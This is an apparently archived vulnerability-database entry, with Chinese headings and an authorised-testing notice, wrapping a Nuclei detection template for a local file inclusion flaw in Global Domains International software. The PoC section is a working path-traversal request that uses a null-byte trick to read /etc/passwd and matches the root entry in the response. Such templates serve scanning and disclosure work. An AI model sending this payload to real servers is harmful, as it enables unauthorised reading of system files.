---
title: 'global-domains-lfi: Global Domains International - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Global Domains International
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/global-domains-lfi.yaml
biupoc_url: https://poc.biu.life/ti/X_kqB_QA-R7jj3BbGnv3idnUh6d0XvSoXGZuVZzvPTV2N1LVgTmu7XOEAi7CM-1PySOrZ84i_6F-24YhrQkG3kq0Tk8ViMB_eayGM_aszs5STWs
references:
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/Exploit-install/ExploitOnCLI/blob/master/update/exploit4arab.txt
- https://uk.linkedin.com/in/keritzy
- https://www.scribd.com/document/799850993/Dork-Pentakil-Team
---

# global-domains-lfi: Global Domains International - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/X_kqB_QA-R7jj3BbGnv3idnUh6d0XvSoXGZuVZzvPTV2N1LVgTmu7XOEAi7CM-1PySOrZ84i_6F-24YhrQkG3kq0Tk8ViMB_eayGM_aszs5STWs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Global Domains International
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Global Domains International is vulnerable to local file inclusion.

## PoC

```yaml
id: global-domains-lfi

info:
  name: Global Domains International - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: Global Domains International is vulnerable to local file inclusion.
  reference:
    - https://cxsecurity.com/issue/WLB-2018020247
    - http://www.nic.ws
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: globaldomains,lfi,traversal,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/kvmlm2/index.dhtml?fname=&language=../../../../../../../../../../etc/passwd%00.jpg&lname=&sponsor=gdi&template=11"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4b0a0048304602210085e161cc5e2a6d0c314aff80e044527079dea3a2a2fd0df5bc2339522777def8022100dada9b87baf8efdc3ae5cb30d2e3efd252891a3c59d79dbc504c2012e8797b44:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_global-domains-lfi-global-domains-international-local-file-inclusion.yaml`](../../pocs/2025/2025_global-domains-lfi-global-domains-international-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/global-domains-lfi.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/Exploit-install/ExploitOnCLI/blob/master/update/exploit4arab.txt
- https://uk.linkedin.com/in/keritzy
- https://www.scribd.com/document/799850993/Dork-Pentakil-Team
